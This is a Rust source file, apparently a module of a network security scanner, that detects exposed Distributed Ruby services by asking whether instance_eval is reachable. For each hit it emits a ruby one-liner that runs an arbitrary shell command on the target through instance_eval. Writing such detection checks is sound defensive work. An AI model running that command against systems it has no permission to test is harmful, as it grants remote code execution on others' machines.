//! Distributed Ruby (DRb): a program that lets others call the methods of a Ruby object.
//!
//! One of those methods runs any code it is given. We only ask if it is there, and do not call it.

use crate::model::{Command, Issue, Port};
use crate::net::Target;

/// `respond_to?(:instance_eval)`. Every part has its length in front: the object (nil is the one the
/// server offers), the method, the number of arguments, the argument, and no block.
const QUESTION: &[u8] = b"\0\0\0\x03\x04\x080\
    \0\0\0\x0f\x04\x08\"\x10respond_to?\
    \0\0\0\x04\x04\x08i\x06\
    \0\0\0\x11\x04\x08:\x12instance_eval\
    \0\0\0\x03\x04\x080";
/// "The call worked" and "the answer is yes".
const YES: &[u8] = b"\0\0\0\x03\x04\x08T\0\0\0\x03\x04\x08T";

pub async fn check(target: &Target, port: &mut Port) {
    if target.ask(QUESTION).await.is_ok_and(|answer| answer == YES) {
        port.issue(open_issue(target));
    }
}

fn open_issue(target: &Target) -> Issue {
    let at = format!("druby://{}:{}", target.url_host(), target.port);
    Issue {
        id: "drb-open".into(),
        title: "Ruby service runs any code".into(),
        what:
            "This Ruby program lets anyone call its methods, and one of them, instance_eval, runs whatever \
               code it is given."
                .into(),
        score: 95,
        commands: vec![Command::new(
            format!("ruby -rdrb -e 'puts DRbObject.new_with_uri(\"{at}\").instance_eval(\"`id`\")'"),
            "runs the command id there. Put any other command in its place",
        )],
    }
}

#[cfg(test)]
mod tests {
    use super::*;
    use crate::checks::dialog::mock::{learn, serve};

    #[tokio::test]
    async fn asks_whether_code_can_be_run() {
        let open = |asked: &[u8]| if asked == QUESTION { YES.to_vec() } else { vec![] };
        let port = learn(&serve(b"", open).await, check).await;
        assert_eq!(port.issues[0].id, "drb-open");
        assert!(port.issues[0].commands[0].run.contains("\"druby://127.0.0.1:"));
        let no = |_: &[u8]| [&YES[..13], b"F"].concat();
        assert!(learn(&serve(b"", no).await, check).await.issues.is_empty());
    }
}
